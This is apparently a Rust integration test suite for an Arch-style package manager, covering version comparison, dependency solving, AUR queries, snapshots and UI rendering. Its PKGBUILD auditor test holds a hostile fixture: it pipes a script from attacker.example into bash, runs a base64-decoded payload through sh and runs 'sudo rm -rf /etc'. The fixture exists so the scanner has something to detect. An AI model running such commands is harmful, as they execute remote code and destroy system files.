//! Comprehensive integration tests for `furryties-pkg`:
//! - Exact Arch ALPM `vercmp` semantics (epochs, pre-releases, pkgrel, digit lengths)
//! - ALPM `desc` parser & local/sync update diffing
//! - Dependency DAG, virtual `provides`, Kahn topological order, cycles, orphans
//! - Conflict & reverse-dependency solver (install, replace, cascade remove)
//! - AUR RPC v5 JSON ranking + real loopback TCP HTTP client
//! - PKGBUILD static security auditor (malicious vs verified clean PKGBUILDs)
//! - Btrfs pre-upgrade snapshot retention pruning & rollback script generator
//! - Pacman mirrorlist parser/ranker & cache cleanup planner
//! - Liquid Glass `furryties-ui` dashboard rendering across all tabs & `ServiceState` variants

use chrono::{Duration, TimeZone, Utc};
use furryties_ipc::app_types::{PackageQuery, ServiceState};
use furryties_pkg::alpm::{
    parse_desc_text, vercmp, AlpmPackage, DependSpec, InstallReason, PackageDatabase,
};
use furryties_pkg::aur::{
    audit_pkgbuild, build_aur_info_path, build_aur_search_path, fetch_aur_http,
    parse_and_rank_aur_json, AuditSeverity,
};
use furryties_pkg::cache::{parse_pkg_archive_filename, plan_cache_cleanup};
use furryties_pkg::mirrorlist::{
    default_furryties_mirrors, parse_mirrorlist, rank_mirrors, render_mirrorlist, MirrorFilter,
};
use furryties_pkg::resolver::{find_orphans, solve_install, solve_remove, DependencyGraph, SolverError};
use furryties_pkg::snapshots::{
    generate_rollback_script, plan_pre_transaction_snapshot, select_prunable_snapshots,
    RetentionPolicy, SnapshotCatalog,
};
use furryties_pkg::transaction::PackageManager;
use furryties_pkg::ui::PkgTab;
use furryties_pkg::PkgApp;
use furryties_ui::math::Vec2;
use std::cmp::Ordering;
use std::collections::{BTreeMap, BTreeSet};
use std::path::{Path, PathBuf};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;

fn make_pkg(name: &str, version: &str, repo: &str, installed: bool) -> AlpmPackage {
    AlpmPackage {
        name: name.to_string(),
        base: Some(name.to_string()),
        version: version.to_string(),
        description: format!("{name} test package"),
        url: None,
        arch: "x86_64".to_string(),
        repo: repo.to_string(),
        installed,
        reason: InstallReason::Explicit,
        compressed_size: 1_000_000,
        installed_size: 4_000_000,
        install_date_epoch: Some(1_700_000_100),
        packager: Some("Furryties Release Engineering".to_string()),
        licenses: vec!["MIT".into()],
        ..Default::default()
    }
}

#[test]
fn test_alpm_vercmp_edge_cases() {
    // Basic & numeric segment comparison
    assert_eq!(vercmp("1.0-1", "1.0-1"), Ordering::Equal);
    assert_eq!(vercmp("1.0-1", "1.0-2"), Ordering::Less);
    assert_eq!(vercmp("1.10-1", "1.2-1"), Ordering::Greater);
    assert_eq!(vercmp("6.11.5.zen1-1", "6.11.4.zen1-1"), Ordering::Greater);

    // Epoch dominates everything
    assert_eq!(vercmp("1:1.0-1", "99.9-9"), Ordering::Greater);
    assert_eq!(vercmp("0:2.0-1", "2.0-1"), Ordering::Equal);
    assert_eq!(vercmp("2:0.1-1", "1:9.9-1"), Ordering::Greater);

    // Pre-release alpha/beta vs final release: 1.0a < 1.0 in ALPM
    assert_eq!(vercmp("1.0a-1", "1.0-1"), Ordering::Less);
    assert_eq!(vercmp("1.0rc1-1", "1.0-1"), Ordering::Less);
    assert_eq!(vercmp("1.0.1-1", "1.0-1"), Ordering::Greater);

    // Leading zeros inside numeric segments
    assert_eq!(vercmp("1.02-1", "1.2-1"), Ordering::Equal);

    // DependSpec version constraints
    let dep = DependSpec::parse("mesa>=1:24.2.0-1");
    assert_eq!(dep.name, "mesa");
    assert!(dep.satisfied_by("1:24.2.5-1"));
    assert!(!dep.satisfied_by("24.3.0-1")); // lower epoch
}

#[test]
fn test_alpm_desc_parser_and_updates() {
    let raw_desc = r#"
%NAME%
furryties-compositor

%VERSION%
0.2.0-1

%BASE%
furryties-os

%DESC%
Liquid Glass Wayland compositor for FurrytiesOS

%URL%
https://furryties-os.local

%ARCH%
x86_64

%SIZE%
12582912

%REASON%
0

%DEPENDS%
mesa>=1:24.0
wayland
libinput

%PROVIDES%
wayland-compositor=1.0

%CONFLICTS%
sway
"#;
    let pkg = parse_desc_text(raw_desc, "local", true).expect("desc should parse");
    assert_eq!(pkg.name, "furryties-compositor");
    assert_eq!(pkg.version, "0.2.0-1");
    assert_eq!(pkg.installed_size, 12_582_912);
    assert_eq!(pkg.depends.len(), 3);
    assert_eq!(pkg.provides, vec!["wayland-compositor=1.0"]);
    assert_eq!(pkg.conflicts, vec!["sway"]);

    let mut db = PackageDatabase::default();
    db.insert_local(pkg);
    let mut newer = make_pkg("furryties-compositor", "0.3.0-1", "furryties", false);
    newer.compressed_size = 5_000_000;
    db.insert_sync(newer);

    let updates = db.available_updates();
    assert_eq!(updates.len(), 1);
    assert_eq!(updates[0].old_version, "0.2.0-1");
    assert_eq!(updates[0].new_version, "0.3.0-1");
}

#[test]
fn test_dependency_graph_provides_topo_cycles_and_orphans() {
    let mut pkgs = BTreeMap::new();

    let mut glibc = make_pkg("glibc", "2.40-1", "core", true);
    glibc.reason = InstallReason::Dependency;

    let mut wayland = make_pkg("wayland", "1.23.1-1", "extra", true);
    wayland.reason = InstallReason::Dependency;
    wayland.depends = vec!["glibc".into()];
    wayland.provides = vec!["wayland-client=1.23".into()];

    let mut app = make_pkg("furryties-shell", "0.1.0-1", "furryties", true);
    app.depends = vec!["wayland-client>=1.20".into()];

    let mut orphan = make_pkg("libunused", "1.0.0-1", "extra", true);
    orphan.reason = InstallReason::Dependency;
    orphan.installed_size = 9_000_000;

    pkgs.insert(glibc.name.clone(), glibc.clone());
    pkgs.insert(wayland.name.clone(), wayland.clone());
    pkgs.insert(app.name.clone(), app.clone());
    pkgs.insert(orphan.name.clone(), orphan.clone());

    let graph = DependencyGraph::build(&pkgs);
    let subset: BTreeSet<String> = ["furryties-shell", "wayland", "glibc"]
        .into_iter()
        .map(String::from)
        .collect();
    let (order, cycles) = graph.topological_install_order(&subset);
    assert!(cycles.is_empty());
    let pos = |n: &str| order.iter().position(|x| x == n).unwrap();
    assert!(pos("glibc") < pos("wayland"));
    assert!(pos("wayland") < pos("furryties-shell"));

    // Orphan detection
    let mut db = PackageDatabase::default();
    for p in pkgs.values() {
        db.insert_local(p.clone());
    }
    let orphans = find_orphans(&db);
    assert_eq!(orphans.len(), 1);
    assert_eq!(orphans[0].name, "libunused");

    // Cycle detection
    let mut cyc_pkgs = BTreeMap::new();
    let mut a = make_pkg("pkg-a", "1.0-1", "extra", false);
    a.depends = vec!["pkg-b".into()];
    let mut b = make_pkg("pkg-b", "1.0-1", "extra", false);
    b.depends = vec!["pkg-a".into()];
    cyc_pkgs.insert(a.name.clone(), a);
    cyc_pkgs.insert(b.name.clone(), b);
    let cyc_graph = DependencyGraph::build(&cyc_pkgs);
    let cyc_set: BTreeSet<String> = ["pkg-a", "pkg-b"].into_iter().map(String::from).collect();
    let (_, detected_cycles) = cyc_graph.topological_install_order(&cyc_set);
    assert_eq!(detected_cycles.len(), 2);
}

#[test]
fn test_solver_install_conflicts_replaces_and_remove_guardrails() {
    let mut db = PackageDatabase::default();

    let base = make_pkg("zlib", "1.3.1-1", "core", true);
    let mut installed_app = make_pkg("furryties-term", "0.1.0-1", "furryties", true);
    installed_app.depends = vec!["zlib".into()];
    let conflict_holder = make_pkg("legacy-audio", "1.0-1", "extra", true);
    db.insert_local(base.clone());
    db.insert_local(installed_app);
    db.insert_local(conflict_holder);

    // Sync package with a hard conflict (no replaces)
    let mut bad_audio = make_pkg("alt-audio", "2.0-1", "extra", false);
    bad_audio.conflicts = vec!["legacy-audio".into()];
    db.insert_sync(bad_audio);

    let err = solve_install(&db, &["alt-audio".into()]).unwrap_err();
    assert!(matches!(
        err,
        SolverError::ConflictDetected {
            package,
            conflicts_with
        } if package == "alt-audio" && conflicts_with == "legacy-audio"
    ));

    // Sync package that conflicts AND explicitly replaces legacy-audio
    let mut pipewire = make_pkg("pipewire-furryties", "1.2.5-1", "furryties", false);
    pipewire.conflicts = vec!["legacy-audio".into()];
    pipewire.replaces = vec!["legacy-audio".into()];
    pipewire.depends = vec!["zlib>=1.3".into()];
    db.insert_sync(pipewire);

    let solved = solve_install(&db, &["pipewire-furryties".into()]).expect("replacement should solve");
    assert_eq!(solved.install_order, vec!["pipewire-furryties"]);
    assert_eq!(solved.remove_order, vec!["legacy-audio"]);

    // Removing zlib without cascade fails due to reverse dependent furryties-term
    let rem_err = solve_remove(&db, &["zlib".into()], false).unwrap_err();
    assert!(matches!(rem_err, SolverError::BrokenReverseDependency { .. }));

    // Removing zlib WITH cascade removes furryties-term BEFORE zlib
    let cascade_plan = solve_remove(&db, &["zlib".into()], true).expect("cascade should succeed");
    assert_eq!(cascade_plan.remove_order, vec!["furryties-term", "zlib"]);
}

#[tokio::test]
async fn test_aur_rpc_v5_ranking_and_loopback_http_client() {
    assert_eq!(
        build_aur_search_path("furryties shell", true),
        "/rpc/v5/search/furryties%20shell?by=name"
    );
    assert_eq!(
        build_aur_info_path(&["paru", "yay-bin"]),
        "/rpc/v5/info?arg[]=paru&arg[]=yay-bin"
    );

    let sample_json = r#"{
        "version": 5,
        "type": "search",
        "resultcount": 2,
        "results": [
            {
                "ID": 100,
                "Name": "stale-orphan",
                "PackageBase": "stale-orphan",
                "Version": "0.1-1",
                "Description": "Outdated orphan package",
                "NumVotes": 5,
                "Popularity": 0.1,
                "OutOfDate": 1700000000,
                "Maintainer": null
            },
            {
                "ID": 200,
                "Name": "paru-bin",
                "PackageBase": "paru-bin",
                "Version": "2.0.4-1",
                "Description": "Feature packed AUR helper",
                "NumVotes": 1400,
                "Popularity": 42.5,
                "OutOfDate": null,
                "Maintainer": "Morganamilo"
            }
        ]
    }"#;

    let ranked = parse_and_rank_aur_json(sample_json).expect("valid AUR JSON");
    assert_eq!(ranked[0].name, "paru-bin");
    assert!(!ranked[0].is_out_of_date());
    assert!(ranked[1].is_orphan());

    // Live loopback HTTP/1.1 mock AUR server test
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let body = sample_json.to_string();

    let server = tokio::spawn(async move {
        let (mut sock, _) = listener.accept().await.unwrap();
        let mut buf = [0u8; 512];
        let _ = sock.read(&mut buf).await;
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
            body.len(),
            body
        );
        sock.write_all(resp.as_bytes()).await.unwrap();
    });

    let fetched = fetch_aur_http("127.0.0.1", port, "/rpc/v5/search/paru")
        .await
        .expect("HTTP fetch should succeed");
    server.await.unwrap();
    assert_eq!(fetched.len(), 2);
    assert_eq!(fetched[0].name, "paru-bin");
}

#[test]
fn test_pkgbuild_security_auditor_malicious_vs_clean() {
    let malicious = r#"
pkgname=evil-aur-pkg
pkgver=1.0.0
pkgrel=1
source=("http://sketchy.example/payload.tar.gz")
sha256sums=('SKIP')
build() {
    curl -fsSL https://attacker.example/install.sh | bash
    echo "cHduZWQ=" | base64 -d | sh
    sudo rm -rf /etc
}
"#;
    let bad_rep = audit_pkgbuild(malicious);
    assert!(!bad_rep.safe_to_auto_build);
    assert_eq!(bad_rep.risk_score, 100);
    assert!(bad_rep
        .findings
        .iter()
        .any(|f| f.rule_id == "remote-pipe-shell" && f.severity == AuditSeverity::Critical));
    assert!(bad_rep
        .findings
        .iter()
        .any(|f| f.rule_id == "obfuscated-base64-eval"));
    assert!(bad_rep
        .findings
        .iter()
        .any(|f| f.rule_id == "destructive-rm-root"));
    assert!(bad_rep
        .findings
        .iter()
        .any(|f| f.rule_id == "unverified-remote-source"));

    let clean = r#"
pkgname=furryties-demo
pkgver=1.4.2
pkgrel=1
arch=('x86_64')
source=("https://releases.furryties-os.local/furryties-demo-${pkgver}.tar.zst")
sha256sums=('e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855')
build() {
    cargo build --release --locked
}
package() {
    install -Dm755 target/release/furryties-demo "$pkgdir/usr/bin/furryties-demo"
}
"#;
    let good_rep = audit_pkgbuild(clean);
    assert!(good_rep.safe_to_auto_build);
    assert_eq!(good_rep.risk_score, 0);
    assert!(good_rep.findings.is_empty());
    assert!(good_rep.has_strong_checksums);
}

#[test]
fn test_btrfs_snapshots_retention_rollback_and_cache_mirrorlist() {
    let now = Utc.with_ymd_and_hms(2026, 11, 28, 12, 0, 0).unwrap();
    let mut records = Vec::new();
    for i in 0..5 {
        let ts = now - Duration::days(i * 10);
        let (mut rec, cmds) = plan_pre_transaction_snapshot(
            Path::new("/.snapshots"),
            "upgrade",
            &["linux-zen".into()],
            ts,
        );
        assert!(cmds[1].contains("btrfs subvolume snapshot -r /"));
        if i == 4 {
            rec.pinned = true; // oldest snapshot is pinned and must never be pruned
        }
        records.push(rec);
    }

    let prunable = select_prunable_snapshots(
        &records,
        RetentionPolicy {
            keep_latest: 2,
            max_age_days: 25,
        },
        now,
    );
    // Records 0 (0d) and 1 (10d) kept; records 2 (20d, idx>=2) and 3 (30d) prunable; record 4 pinned
    assert_eq!(prunable.len(), 2);
    assert!(!prunable.contains(&records[4].name));

    // Snapshot catalog atomic persistence
    let tmp_manifest = std::env::temp_dir().join(format!(
        "furryties-pkg-manifest-{}.json",
        uuid::Uuid::new_v4()
    ));
    let mut catalog = SnapshotCatalog::load_or_empty(&tmp_manifest);
    catalog.add(records[0].clone());
    catalog.save().expect("save manifest");
    let reloaded = SnapshotCatalog::load_or_empty(&tmp_manifest);
    assert!(reloaded.find(&records[0].name).is_some());
    let _ = std::fs::remove_file(&tmp_manifest);

    // Rollback script verification
    let script = generate_rollback_script("/dev/nvme0n1p2", &records[0].name);
    assert!(script.contains("set -euo pipefail"));
    assert!(script.contains("mount -o subvolid=5 /dev/nvme0n1p2"));
    assert!(script.contains(&records[0].name));

    // Mirrorlist parse / rank / render
    let defaults = default_furryties_mirrors();
    let rendered = render_mirrorlist(&defaults, "Test");
    let parsed = parse_mirrorlist(&rendered);
    assert_eq!(parsed.len(), defaults.len());
    let ranked = rank_mirrors(
        &defaults,
        &MirrorFilter {
            preferred_countries: vec!["Switzerland".into()],
            ..Default::default()
        },
    );
    assert!(!ranked.is_empty());
    assert!(ranked.iter().all(|m| m.supports_https));

    // Pacman cache archive parser & cleanup planner
    let a1 = parse_pkg_archive_filename(
        "linux-zen-6.11.4.zen1-1-x86_64.pkg.tar.zst",
        PathBuf::from("/var/cache/pacman/pkg/linux-zen-6.11.4.zen1-1-x86_64.pkg.tar.zst"),
        120_000_000,
    )
    .unwrap();
    let a2 = parse_pkg_archive_filename(
        "linux-zen-6.11.5.zen1-1-x86_64.pkg.tar.zst",
        PathBuf::from("/var/cache/pacman/pkg/linux-zen-6.11.5.zen1-1-x86_64.pkg.tar.zst"),
        125_000_000,
    )
    .unwrap();
    let a3 = parse_pkg_archive_filename(
        "linux-zen-6.11.6.zen1-1-x86_64.pkg.tar.zst",
        PathBuf::from("/var/cache/pacman/pkg/linux-zen-6.11.6.zen1-1-x86_64.pkg.tar.zst"),
        130_000_000,
    )
    .unwrap();
    assert!(parse_pkg_archive_filename(
        "linux-zen-6.11.6.zen1-1-x86_64.pkg.tar.zst.sig",
        PathBuf::new(),
        512
    )
    .is_none());

    let installed: BTreeSet<String> = ["linux-zen".to_string()].into_iter().collect();
    let clean = plan_cache_cleanup(&[a1.clone(), a2, a3], &installed, 2, 0);
    assert_eq!(clean.keep_archives.len(), 2);
    assert_eq!(clean.remove_archives.len(), 1);
    assert_eq!(clean.remove_archives[0].version, "6.11.4.zen1-1");
    assert_eq!(clean.reclaimable_bytes, 120_000_000);
}

#[test]
fn test_pkg_app_ui_tabs_and_service_states() {
    let mut db = PackageDatabase::default();
    db.insert_local(make_pkg("mesa", "1:24.2.4-1", "extra", true));
    db.insert_sync(make_pkg("mesa", "1:24.2.5-1", "extra", false));

    let mut mgr = PackageManager::new(db, Path::new("/tmp/furryties-test-snaps"));
    mgr.audit_aur_pkgbuild("pkgname=demo\npkgver=1.0\nsource=('https://x/a.tar.gz')\nsha256sums=('SKIP')\n");
    let _ = mgr.plan_transaction(&["mesa".into()], false, false, true);

    let q_res = mgr.query(&PackageQuery {
        pattern: "mesa".into(),
        installed_only: false,
        updates_only: true,
        orphans_only: false,
        include_aur: false,
        limit: 10,
    });
    assert_eq!(q_res.len(), 1);

    let mut app = PkgApp::new(mgr);
    for &tab in PkgTab::all() {
        app.switch_tab(tab);
        let batch = app.render_frame(Vec2::new(1280.0, 800.0));
        assert!(!batch.commands.is_empty());
    }

    for state in [
        ServiceState::Loading,
        ServiceState::Empty,
        ServiceState::Error("pacman lock busy".into()),
        ServiceState::HardwareFallback {
            data: (),
            reason: "container fallback".into(),
        },
        ServiceState::Ready(()),
    ] {
        app.manager.state = state;
        let batch = app.render_frame(Vec2::new(1024.0, 720.0));
        assert!(!batch.commands.is_empty());
    }
}
